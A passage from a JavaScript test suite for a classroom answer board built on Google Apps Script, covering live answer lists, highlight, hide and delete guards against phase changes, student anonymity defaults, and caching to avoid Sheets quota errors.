  const res = h.context.getLessonReviewGrid('u1', lessonId);
  assert.equal(res.success, false);
});

test('getMyLessonTrajectory: 未投稿なら空 (先に他人を見せない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);

  h.setEmail('child9@example.com');
  const res = h.context.getMyLessonTrajectory('u1');
  assert.equal(res.success, true);
  assert.equal(Array.from(res.data.phases).length, 0);
});

// =====================================================================
// 授業中の回答一覧 (getLessonLiveAnswers / toggleLessonHighlight)
//
// Why: 一覧とボードが別のシートを見ると、一覧で押したハイライトが別の児童の行に付く。
//   「一覧が読むシート = ボードの config が指すシート」を pin する。
// =====================================================================

// 3 人が「考える」に投稿した状態を作る (teacher に戻して返す)。
function seedThinkPhase(h, lessonId) {
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  submitAs(h, 'a@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 2, reason: '自首を勧める', class: '6年1組', name: 'あおい' });
  submitAs(h, 'b@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '迷う', class: '6年1組', name: 'ぼたん' });
  submitAs(h, 'c@example.com', { lessonId, phaseIndex: 0, numericX: 5, numericY: 4, reason: '逃がす', class: '6年1組', name: 'ちひろ' });
  h.setEmail('teacher@example.com');
}

test('getLessonLiveAnswers: 入力フェーズは名前つきの全回答を行番号つきで返す (教師の手元用)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);

  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.supported, true);
  const rows = Array.from(res.data.rows);
  assert.deepEqual(rows.map(r => r.name), ['あおい', 'ぼたん', 'ちひろ']);
  assert.deepEqual(rows.map(r => r.rowIndex), [2, 3, 4], 'ボードのハイライトと同じ行番号');
  assert.equal(rows[0].reason, '自首を勧める');
  assert.equal(rows[0].highlight, false);
  assert.ok(rows[0].timestamp, '届いた順に並べるための時刻');
  assert.equal(res.data.phase.index, 0);
  assert.equal(res.data.phase.sourceSheetName, 'phase1');
  assert.equal(res.data.axis.boardMode, 'matrix');
  assert.deepEqual(Array.from(res.data.classes), ['6年1組']);
  assert.equal(res.data.pending, null, '最初の入力フェーズでは未提出は分からない (名簿を持たない)');
});

test('getLessonLiveAnswers: 「出会う」ではボードと同じ「考える」のシートを読む', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  advanceAsTeacher(h, lessonId, 1);

  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(res.data.phase.name, '出会う');
  assert.equal(res.data.phase.sourceSheetName, 'phase1');
  assert.equal(Array.from(res.data.rows).length, 3);
});

test('getLessonLiveAnswers: 「もう一度考える」は前の入力フェーズに答えてまだ送っていない児童を返す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  advanceAsTeacher(h, lessonId, 3);
  submitAs(h, 'a@example.com', { lessonId, phaseIndex: 3, numericX: 2, numericY: 2, reason: 'やはり自首', addedInsight: '友の未来', class: '6年1組', name: 'あおい' });
  h.setEmail('teacher@example.com');

  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(res.data.phase.sourceSheetName, 'phase4');
  const rows = Array.from(res.data.rows);
  assert.equal(rows.length, 1);
  assert.equal(rows[0].addedInsight, '友の未来');
  assert.deepEqual(Array.from(res.data.pending).map(p => p.name).sort(), ['ちひろ', 'ぼたん']);
});

test('getLessonLiveAnswers: 変化が無ければ rows を省く (polling の転送量を抑える)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);

  const first = h.context.getLessonLiveAnswers('u1', lessonId);
  const same = h.context.getLessonLiveAnswers('u1', lessonId, { sinceSig: first.data.sig });
  assert.equal(same.data.unchanged, true);
  assert.equal(same.data.rows, undefined);

  // 置き直し (同じ児童・同じ行数) でも sig は変わる
  submitAs(h, 'b@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 3, reason: 'やっぱり逃がす', class: '6年1組', name: 'ぼたん' });
  h.setEmail('teacher@example.com');
  const changed = h.context.getLessonLiveAnswers('u1', lessonId, { sinceSig: first.data.sig });
  assert.notEqual(changed.data.unchanged, true);
  assert.equal(Array.from(changed.data.rows).find(r => r.name === 'ぼたん').numericX, 4);
});

test('getLessonLiveAnswers: HIGHLIGHT 列 (ボードのハイライトが足す) を読む', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  const sheet = h.nativeSheets.get('phase1');
  sheet._data[0][8] = 'HIGHLIGHT';
  sheet._data[2][8] = 'TRUE';

  const rows = Array.from(h.context.getLessonLiveAnswers('u1', lessonId).data.rows);
  assert.deepEqual(rows.map(r => r.highlight), [false, true, false]);
});

test('getLessonLiveAnswers: polling 経路は lesson 行を cache 越しに読む (429 storm 対策)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  let guarded = 0;
  h.context.withStampedeGuard_ = (o) => { guarded++; return o.loader(); };
  assert.equal(h.context.getLessonLiveAnswers('u1', lessonId).success, true);
  assert.ok(guarded >= 1, '__findLessonByIdCached_ を通る');
});

test('getLessonLiveAnswers: 所有者以外 (児童) は取得できない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  h.setEmail('a@example.com');
  assert.equal(h.context.getLessonLiveAnswers('u1', lessonId).success, false);
});

test('getLessonLiveAnswers: Form を使う授業は supported:false (列の意味が違うので出さない)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', '従来', 'doutoku-3phase');
  const res = h.context.getLessonLiveAnswers('u1', draft.data.lesson.lessonId);
  assert.equal(res.success, true);
  assert.equal(res.data.supported, false);
});

test('getLessonLiveAnswers: ● → ★ を開いているときだけ児童ごとの変化を返す (同じ polling に乗せる)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThreeStudents(h, lessonId);

  const plain = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(plain.data.change, null, '既定では読まない (入力フェーズ全部を読むので)');

  const res = h.context.getLessonLiveAnswers('u1', lessonId, { includeChange: true });
  const students = Array.from(res.data.change.students);
  assert.deepEqual(students.map(s => s.name), ['はるき', 'そら', 'みお'], '見取りグリッドと同じ並び');
  // ☆ を「ボードに出ている側」にだけ出すため、各回答がどのシートのものかを持つ
  assert.equal(students[0].first.sheetName, 'phase1');
  assert.equal(students[0].last.sheetName, 'phase4');
  assert.equal(res.data.phase.sourceSheetName, 'phase4');
  assert.ok(Number.isInteger(students[0].last.rowIndex));

  // ● → ★ の有無で sig が変わる (切り替えた直後に古い形の応答を「変更なし」で返さない)
  assert.notEqual(plain.data.sig, res.data.sig);
  const same = h.context.getLessonLiveAnswers('u1', lessonId, { includeChange: true, sinceSig: res.data.sig });
  assert.equal(same.data.unchanged, true);
});

test('getLessonReviewGrid: 共通化後も入力フェーズが無ければ空を返す', () => {
  const h = loadContext();
  const res = h.context.__buildLessonChangeStudents_({ phases: [{ name: '議論', screenRole: 'discuss' }] });
  assert.equal(res.phaseCount, 0);
  assert.equal(Array.from(res.students).length, 0);
});

test('toggleLessonHighlight: 一覧が見ていたシート・行をボードと同じ toggleHighlight に照合させて委ねる', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  const calls = [];
  h.context.toggleHighlight = (uid, row, expect) => { calls.push([uid, row, Object.assign({}, expect)]); return { success: true, highlighted: true }; };

  const res = h.context.toggleLessonHighlight('u1', lessonId, 3, 'phase1', 'b@example.com');
  assert.equal(res.success, true);
  // 照合 (ボードの config / その行の児童) は executeBoardRowOperation_ が行ロックの中で行う
  assert.equal(calls.length, 1);
  assert.equal(calls[0][1], 3);
  assert.equal(calls[0][2].expectedSpreadsheetId, 'native_ss_1');
  assert.equal(calls[0][2].expectedSheetName, 'phase1');
  assert.deepEqual(Object.assign({}, calls[0][2].rowIdentity), { column: 2, value: 'b@example.com' });
});

test('toggleLessonHighlight: フェーズが変わって一覧のシートが古ければ書かない (別の児童に付けない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  advanceAsTeacher(h, lessonId, 3);
  let called = false;
  h.context.toggleHighlight = () => { called = true; return { success: true }; };

  const res = h.context.toggleLessonHighlight('u1', lessonId, 3, 'phase1');
  assert.equal(res.success, false);
  assert.match(res.message, /^PHASE_CHANGED/);
  assert.equal(called, false);
});

test('toggleLessonHidden_: 一覧が見ていたシート・行を toggleAnswerHidden_ に照合させて委ねる。フェーズが変われば書かない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  const calls = [];
  h.context.toggleAnswerHidden_ = (uid, row, expect) => { calls.push([uid, row, Object.assign({}, expect)]); return { success: true, hidden: true }; };

  const res = h.context.toggleLessonHidden_('u1', lessonId, 3, 'phase1', 'b@example.com');
  assert.equal(res.success, true);
  assert.equal(calls.length, 1);
  assert.equal(calls[0][1], 3);
  assert.equal(calls[0][2].expectedSheetName, 'phase1');
  assert.deepEqual(Object.assign({}, calls[0][2].rowIdentity), { column: 2, value: 'b@example.com' });

  const stale = h.context.toggleLessonHidden_('u1', lessonId, 3, 'phaseX', 'b@example.com');
  assert.equal(stale.success, false);
  assert.match(stale.message, /^PHASE_CHANGED/);
  assert.equal(calls.length, 1);

  // その行の児童が分からなければ書かない (☆ と違って省けない)
  const noEmail = h.context.toggleLessonHidden_('u1', lessonId, 3, 'phase1', '');
  assert.equal(noEmail.success, false);
  assert.match(noEmail.message, /^ROW_CHANGED/);
  assert.equal(calls.length, 1);

  h.setEmail('a@example.com');
  const student = h.context.toggleLessonHidden_('u1', lessonId, 3, 'phase1', 'b@example.com');
  assert.equal(student.success, false);
  assert.equal(calls.length, 1);
});

// 管理パネルの回答一覧からの削除。ボードの deleteAnswerRow に委ねる前に、一覧のシートが
//   いまボードの config が指すシートかを確かめる (別のフェーズの同じ行番号を消さない)。
function stubBoardConfig(h, sheetName) {
  h.context.getUserConfig = () => ({ success: true, config: { spreadsheetId: 'native_ss_1', sheetName } });
}

test('deleteLessonAnswer_: 一覧のシートがボードと同じなら、行と時刻を deleteAnswerRow に渡す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  stubBoardConfig(h, 'phase1');
  const calls = [];
  h.context.deleteAnswerRow = (uid, row, ts, id) => { calls.push([uid, row, ts, Object.assign({}, id)]); return { success: true }; };

  const res = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phase1', '2026-11-17T01:00:00.000Z', 'b@example.com');
  assert.equal(res.success, true);
  // 時刻と、その行の児童 (メールの列) の両方を行ロックの中で照合させる
  assert.deepEqual(calls, [['u1', 3, '2026-11-17T01:00:00.000Z', { column: 2, value: 'b@example.com' }]]);
});

test('deleteLessonAnswer_: フェーズが変わっていれば消さない (一覧のシートが古い / ボードが別のシート)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  let called = false;
  h.context.deleteAnswerRow = () => { called = true; return { success: true }; };

  // ボードの config がまだ別のシートを指している
  stubBoardConfig(h, 'other');
  const stale = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phase1', '2026-11-17T01:00:00.000Z', 'b@example.com');
  assert.equal(stale.success, false);
  assert.match(stale.message, /^PHASE_CHANGED/);

  // 一覧が見ていたシートが、いまのフェーズのシートではない
  stubBoardConfig(h, 'phase1');
  const old = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phaseX', '2026-11-17T01:00:00.000Z', 'b@example.com');
  assert.equal(old.success, false);
  assert.match(old.message, /^PHASE_CHANGED/);
  assert.equal(called, false);
});

test('deleteLessonAnswer_: 時刻かメールが無ければ消さない / 児童からは呼べない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  stubBoardConfig(h, 'phase1');
  let called = false;
  h.context.deleteAnswerRow = () => { called = true; return { success: true }; };

  const noTs = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phase1', '', 'b@example.com');
  assert.equal(noTs.success, false);
  assert.match(noTs.message, /^ROW_CHANGED/);
  const noEmail = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phase1', '2026-11-17T01:00:00.000Z', '');
  assert.equal(noEmail.success, false);
  assert.match(noEmail.message, /^ROW_CHANGED/);

  h.setEmail('a@example.com');
  const student = h.context.deleteLessonAnswer_('u1', lessonId, 3, 'phase1', '2026-11-17T01:00:00.000Z', 'b@example.com');
  assert.equal(student.success, false);
  assert.equal(called, false);
});

// =====================================================================
// config パッチが実際の検証を通るか (本番で「開始」が失敗した回帰)
//
// Why これが要るか: パッチの中身だけを assert しても、それが
//   validateConfig を通るかは分からない。実際 answer と reason を同じ列 (6) に
//   割り当てていたため validateMapping の「列インデックス重複」で弾かれ、
//   教師が「開始」を押した瞬間に「設定検証エラー」で落ちていた。
//   ここでは本物の validators.js に通して、その経路ごと pin する。
// =====================================================================

const VALIDATORS_SOURCE = fs.readFileSync(path.resolve(__dirname, '../src/validators.js'), 'utf8');
const HELPERS_SOURCE = fs.readFileSync(path.resolve(__dirname, '../src/helpers.js'), 'utf8');

function loadValidator() {
  const ctx = {
    console: { log: () => {}, warn: () => {}, error: () => {} },
    SYSTEM_LIMITS: { DEFAULT_PAGE_SIZE: 20, MAX_PAGE_SIZE: 100 }
  };
  vm.createContext(ctx);
  vm.runInContext(HELPERS_SOURCE, ctx, { filename: 'helpers.js' });
  vm.runInContext(VALIDATORS_SOURCE, ctx, { filename: 'validators.js' });
  return ctx.validateConfig;
}

test('native phase の config パッチが validateConfig を通る (全 5 フェーズ)', () => {
  const validateConfig = loadValidator();
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = '1g7cGEiskD7w7DO2a6lSjSsgYHwa_vYRyLnk_BI5fYmY';
    phases[i].sheetName = 'phase' + (i + 1);
    phases[i].columnMapping = h.context.__nativeColumnMapping_(phases[i].formTemplate);
  }
  phases[0].templateOptions = { xLow: '自首を勧める', xHigh: '逃がす', yLow: '迷いあり', yHigh: '迷いなし' };

  for (let i = 0; i < phases.length; i++) {
    const patch = h.context.__buildPhaseConfigPatch_(phases[i], lessonJson, 'lesson_x');
    const res = validateConfig(JSON.parse(JSON.stringify(patch)));
    assert.equal(res.isValid, true,
      `phase ${i} の patch が検証を通らない: ${JSON.stringify(res.errors)}`);
  }
});

test('__nativeColumnMapping_: answer と reason を同じ列にしない', () => {
  const h = loadContext();
  // validateMapping は numericX / numericY だけ重複を免除する
  //   (「立場」列を answer としても numericX としても見る設計)。
  //   それ以外が重複すると config 保存が落ちる。
  for (const tpl of ['matrix', 'numberline', 'board', 'pie']) {
    const m = h.context.__nativeColumnMapping_(tpl);
    const checked = Object.keys(m).filter((k) => k !== 'numericX' && k !== 'numericY');
    const idx = checked.map((k) => m[k]);
    assert.equal(new Set(idx).size, idx.length, `${tpl} で列が重複している: ${JSON.stringify(m)}`);
  }
});

test('__nativeColumnMapping_: answer は必須。matrix は座標、board は本文に割り当てる', () => {
  const h = loadContext();
  // answer は validateMapping の必須列なので、どのテンプレでも必ず存在する。
  for (const tpl of ['matrix', 'numberline', 'board', 'pie']) {
    assert.equal(typeof h.context.__nativeColumnMapping_(tpl).answer, 'number', tpl);
  }
  // matrix は「回答 = 座標」なので answer は軸列 (4)、本文は reason (6)。
  //   象限キーワード抽出が reason を見るので reason も必須。
  const mx = h.context.__nativeColumnMapping_('matrix');
  assert.equal(mx.answer, 4);
  assert.equal(mx.numericX, 4);
  assert.equal(mx.numericY, 5);
  assert.equal(mx.reason, 6);
  // board は自由記述そのものが回答。
  const bd = h.context.__nativeColumnMapping_('board');
  assert.equal(bd.answer, 6);
  assert.equal(bd.reason, undefined);
});

// =====================================================================
// 匿名性 (デジタルシティズンシップ)
//
// 授業モードは道徳的な立場を表明する場なので、児童同士に名前を見せない。
// 「誰の意見か」が見えると同調圧力が働く (少数派だと分かると言い直す等)。
// 教師は isOwnBoard なのでこの設定に関わらず名前を見られる。
// =====================================================================

test('授業モードは児童同士に名前を見せない (ボードの既存設定を引き継がない)', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phases = lessonJson.phases;
  for (let i = 0; i < phases.length; i++) {
    phases[i].spreadsheetId = 'ss1';
    phases[i].sheetName = 'phase' + (i + 1);
  }
  for (let i = 0; i < phases.length; i++) {
    const patch = h.context.__buildPhaseConfigPatch_(phases[i], lessonJson, 'l1');
    assert.equal(patch.displaySettings.showNames, false,
      `phase ${i} で名前が見える設定になっている`);
    // リアクションも同じ扱い (いいね数で意見の価値が決まる場にしない)
    assert.equal(patch.displaySettings.showReactions, false,
      `phase ${i} でリアクションが効く設定になっている`);
  }
});

test('phase が明示的に showReactions=true を指定した場合だけリアクションを出す', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phase = lessonJson.phases[1];
  phase.spreadsheetId = 'ss1';
  phase.sheetName = 'phase2';
  phase.displaySettings = { showReactions: true };
  const patch = h.context.__buildPhaseConfigPatch_(phase, lessonJson, 'l1');
  assert.equal(patch.displaySettings.showReactions, true);
  assert.equal(patch.displaySettings.showNames, false, '名前の既定は変わらない');
});

test('phase が明示的に showNames=true を指定した場合だけ従う', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phase = lessonJson.phases[0];
  phase.spreadsheetId = 'ss1';
  phase.sheetName = 'phase1';
  phase.displaySettings = { showNames: true };
  const patch = h.context.__buildPhaseConfigPatch_(phase, lessonJson, 'l1');
  assert.equal(patch.displaySettings.showNames, true);
});

test('掲示板モード (Form 経由) の授業は既存の設定を尊重する', () => {
  const h = loadContext();
  const draft = h.context.createLessonDraft('u1', '通常授業', 'doutoku-3phase');
  const lessonJson = draft.data.lesson.lessonJson;
  const phase = lessonJson.phases[0];
  phase.formUrl = 'https://forms.example/1';
  phase.spreadsheetId = 'ss1';
  phase.sheetName = 'フォームの回答 1';
  const patch = h.context.__buildPhaseConfigPatch_(phase, lessonJson, 'l1');
  // native ではないので showNames に手を出さない (config 側の設定が生きる)
  assert.equal(patch.displaySettings.showNames, undefined);
});

// =====================================================================
// lesson 行の短期 cache (__findLessonByIdCached_) — 2026-09-08 の 429 storm 対策
// =====================================================================
// Why: 投稿 1 件 = lessons シート 2 read、ふりかえりで全員が 1 read ずつ、が quota を焼いた。
//   cache しても「教師が進めた直後に古いフェーズで受理しない」が守られることをここで固定する。

// helpers.js (withStampedeGuard_ / saveToCacheWithSizeCheck_) を本物で載せ、CacheService を
//   実際に値を保持する store にする。
function withRealCache(h) {
  const store = new Map();
  const ops = [];
  h.context.CacheService = {
    getScriptCache: () => ({
      get: (k) => { ops.push('get:' + k); return store.has(k) ? store.get(k) : null; },
      put: (k, v) => { ops.push('put:' + k); store.set(k, v); },
      remove: (k) => { ops.push('remove:' + k); store.delete(k); }
    })
  };
  h.context.PropertiesService = { getScriptProperties: () => ({ getProperty: () => null, setProperty: () => {} }) };
  h.context.Utilities.sleep = () => {};
  // helpers.js は getConfigOrDefault / getCachedProperty_ も本物で定義し直すので、テストの stub を戻す。
  const keep = { getConfigOrDefault: h.context.getConfigOrDefault, getCachedProperty_: h.context.getCachedProperty_ };
  vm.runInContext(HELPERS_SOURCE, h.context, { filename: 'helpers.js' });
  Object.assign(h.context, keep);
  const reads = { lessons: 0 };
  const origGetDataRange = h.lessonsSheet.getDataRange;
  h.lessonsSheet.getDataRange = function () { reads.lessons++; return origGetDataRange.apply(this, arguments); };
  return { store, ops, reads };
}

test('lesson 行 cache: 児童の投稿は lessons シートを 1 回も余分に読まず、2 人目以降は cache から引く', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const { reads } = withRealCache(h);

  const r1 = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'a' });
  assert.equal(r1.success, true, r1.message);
  const afterFirst = reads.lessons;
  assert.ok(afterFirst <= 1, `1 人目の投稿で lessons を読むのは高々 1 回 (実際 ${afterFirst})`);

  const r2 = submitAs(h, 'child2@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 4, reason: 'b' });
  assert.equal(r2.success, true, r2.message);
  assert.equal(reads.lessons, afterFirst, '2 人目は lessons を読まない (cache)');
});

test('lesson 行 cache: 教師がフェーズを進めると cache が捨てられ、古いフェーズへの投稿は拒否される', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const { ops } = withRealCache(h);

  // 児童の polling が cache を温める
  assert.equal(h.context.__getViewerLessonPhase_('u1').screenRole, 'input');
  const keyBefore = h.context.__lessonRecordCacheKey_(lessonId);

  // 教師が「議論する」へ (出会うの間は、まだ送っていない児童が考えるに送れるので、議論で確かめる)
  advanceAsTeacher(h, lessonId, 2);
  assert.ok(ops.includes('remove:' + keyBefore), '__updateLessonRow_ が lesson 行 cache を捨てる');
  // 版も上がる: 書き込みの直前に読み始めた古い loader が put し直しても、新しい key は別物。
  assert.notEqual(h.context.__lessonRecordCacheKey_(lessonId), keyBefore, 'lesson 行 cache の版が上がる');

  // 古い画面 (phaseIndex 0) からの投稿はサーバが拒否する
  const stale = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'late' });
  assert.equal(stale.success, false);
  assert.match(stale.message, /PHASE_CHANGED|いまは考えを送る時間ではありません/);
});

test('lesson 行 cache: 他が読んでいる間 (flight 中) の polling は直前の値を返し、投稿の判定は返さない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const { store, reads } = withRealCache(h);

  // 1 回読んで latest を作る
  assert.ok(h.context.__findLessonByIdCached_(lessonId).lesson);
  const key = h.context.__lessonRecordCacheKey_(lessonId);
  assert.ok(store.has(key + ':latest'));
  // version が上がった (key は消え、latest だけ残り、誰かが読んでいる) 状況を作る
  store.delete(key);
  store.set(key + ':flight', '1');
  const before = reads.lessons;

  const polled = h.context.__findLessonByIdCached_(lessonId);
  assert.ok(polled && polled.lesson, 'polling は直前の値で足りる');
  assert.equal(reads.lessons, before, 'polling は読まない');

  const strict = h.context.__findLessonByIdCached_(lessonId, { noStale: true });
  assert.ok(strict && strict.lesson);
  assert.equal(reads.lessons, before + 1, '投稿の判定は待って自分で読む (stale を受けない)');
});

// =====================================================================
// 回答シートの読み (航跡 / 教師の一覧) の stampede guard
// Why: 「ふりかえる」に入った瞬間に学級全員が同時に自分の航跡を読む。cache は最初の 1 件が
//   埋めるが、その前に来た全員が同じシートを読むと Sheets API の read quota が焼ける
//   (2026-09-30 の 429)。読むのは 1 件、残りは埋まるのを待つ、を固定する。
// =====================================================================

test('回答シートの読み: 他が読んでいる間 (flight 中) は待って cache から取り、シートを読まない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  const { store } = withRealCache(h);
  const sheet = h.nativeSheets.get('phase1');
  let sheetReads = 0;
  const origGetDataRange = sheet.getDataRange;
  sheet.getDataRange = function () { sheetReads++; return origGetDataRange.apply(this, arguments); };
  const phaseDef = { spreadsheetId: 'native_ss_1', sheetName: 'phase1' };
  const key = h.context.__phaseRowsCacheKey_(phaseDef, 'u1');

  // 先頭の 1 件が読んで cache を埋める
  assert.equal(h.context.__readAllLessonRows_(phaseDef, { boardUserId: 'u1' }).length, 3);
  assert.equal(sheetReads, 1);
  assert.ok(store.has(key), '全行が cache に入る');
  assert.ok(!store.has(key + ':flight'), '読み終えたら flight を外す');

  // 2 人目以降は cache から (シートを読まない)
  assert.equal(h.context.__readAllLessonRows_(phaseDef, { boardUserId: 'u1' }).length, 3);
  assert.equal(sheetReads, 1);

  // 誰かが読んでいる最中 (flight 中) に来た読みは、待っている間に埋まれば cache から取る
  store.delete(key);
  store.set(key + ':flight', '1');
  let sleeps = 0;
  h.context.Utilities.sleep = () => { sleeps++; if (sleeps === 2) store.set(key, JSON.stringify([{ email: 'x' }])); };
  const waited = h.context.__readAllLessonRows_(phaseDef, { boardUserId: 'u1' });
  assert.equal(waited.length, 1, '待っている間に埋まった cache を返す');
  assert.equal(sheetReads, 1, 'シートは読まない');
  assert.ok(sleeps >= 2 && sleeps <= 4);

  // 待っても埋まらなければ自分で読む (止まるより読む)
  store.delete(key);
  store.set(key + ':flight', '1');
  h.context.Utilities.sleep = () => {};
  assert.equal(h.context.__readAllLessonRows_(phaseDef, { boardUserId: 'u1' }).length, 3);
  assert.equal(sheetReads, 2);
});

test('回答シートの読み: 読み込み失敗 (見出し行なし) は guard 経由でも cache しない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const { store } = withRealCache(h);
  h.context.openSpreadsheet = () => ({ getSheet: () => ({ getDataRange: () => ({ getValues: () => [] }) }) });
  const rows = h.context.__readAllLessonRows_({ spreadsheetId: 'ss', sheetName: 'phase1' }, { boardUserId: 'u1' });
  assert.equal(rows.length, 0);
  assert.ok(![...store.keys()].some(k => k.startsWith('lesson_rows_') && !k.endsWith(':flight')), '失敗は cache しない');
});

test('__findOwnLessonRow_: 全行 1 回読みで自分の行を見つける (寸法 + email 列の 2 read をやめた)', () => {
  const h = loadContext();
  const sheet = createSheet(['ts', 'email', 'class', 'name', 'x', 'y', 'reason', 'insight'], 'phase1');
  sheet.appendRow(['t1', 'A@Example.com', '', '', 1, 1, 'r', '']);
  sheet.appendRow(['t2', 'b@example.com', '', '', 2, 2, 'r', '']);
  let dims = 0;
  sheet.getLastRow = () => { dims++; return sheet._data.length; };
  assert.equal(h.context.__findOwnLessonRow_(sheet, 'a@example.com'), 2);
  assert.equal(h.context.__findOwnLessonRow_(sheet, 'b@example.com'), 3);
  assert.equal(h.context.__findOwnLessonRow_(sheet, 'zzz@example.com'), -1);
  assert.equal(dims, 0, 'getLastRow (metadata read) を使わない');
});

// =====================================================================
// 読み込み失敗 (429 等) を「授業なし」「回答なし」として固定しない
// =====================================================================

function withMemCache(h) {
  const store = new Map();
  h.context.CacheService = { getScriptCache: () => ({
    get: (k) => store.has(k) ? store.get(k) : null, put: (k, v) => store.set(k, v), remove: (k) => store.delete(k)
  }) };
  h.context.saveToCacheWithSizeCheck_ = (k, v) => { store.set(k, JSON.stringify(v)); return true; };
  return store;
}

test('__getViewerLessonPhase_: lesson 行が読めないときは直前のフェーズを返す (児童の画面を授業から外さない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const store = withMemCache(h);
  const first = h.context.__getViewerLessonPhase_('u1');
  assert.equal(first.lessonId, lessonId);

  store.delete('lesson_phase_v2_u1');                       // 10 秒 cache が切れた
  h.context.__findLessonByIdCached_ = () => null;         // lessons シートが 429 で読めない
  const polled = h.context.__getViewerLessonPhase_('u1');
  assert.ok(polled && polled.lessonId === lessonId, '直前のフェーズを返す');
  assert.ok(!store.has('lesson_phase_v2_u1'), '失敗は cache しない');
  assert.equal(h.context.__getViewerLessonPhase_('u1', { fresh: true }), null, '投稿の検証は古いフェーズで受理しない');
});

test('__readAllLessonRows_: 見出し行すら読めない (読み込み失敗) ときは cache しない', () => {
  const h = loadContext();
  const store = withMemCache(h);
  h.context.openSpreadsheet = () => ({ getSheet: () => ({ getDataRange: () => ({ getValues: () => [] }) }) });
  const rows = h.context.__readAllLessonRows_({ spreadsheetId: 'ss', sheetName: 'phase1' }, { boardUserId: 'u1' });
  assert.equal(rows.length, 0);
  assert.ok(![...store.keys()].some(k => k.startsWith('lesson_rows_')));
});

// =====================================================================
// 同じ児童の行が複数あるとき (復旧直後など) は最新の行を採用する
// =====================================================================

test('__findOwnLessonRow_ / 自分の記録: 同じ児童の行が複数あれば最後の行を使う', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const sheet = h.nativeSheets.get('phase1');
  sheet.appendRow(['2026-09-29T05:00:00.000Z', 'dup@example.com', '6年4組', 'D', 1, 1, '最初', '']);
  sheet.appendRow(['2026-09-29T05:22:00.000Z', 'dup@example.com', '6年4組', 'D', 5, 5, '送り直し', '']);
  assert.equal(h.context.__findOwnLessonRow_(sheet, 'dup@example.com'), 3, '最後の行');

  h.setEmail('dup@example.com');
  const tj = h.context.getMyLessonTrajectory('u1');
  assert.equal(tj.data.phases[0].reason, '送り直し');
  // 置き直しは最後の行を上書きし、行数は増えない
  const before = sheet._data.length;
  assert.equal(h.context.submitLessonAnswer('u1', { lessonId, phaseIndex: 0, numericX: 2, numericY: 2, reason: '三回目', class: '6年4組', name: 'D' }).success, true);
  assert.equal(sheet._data.length, before);
  assert.equal(sheet._data[2][6], '三回目');
});

// =====================================================================
// 送信を断った理由 / 受理した位置を必ず記録する
// =====================================================================

function captureLogs(h) {
  const warns = [], logs = [];
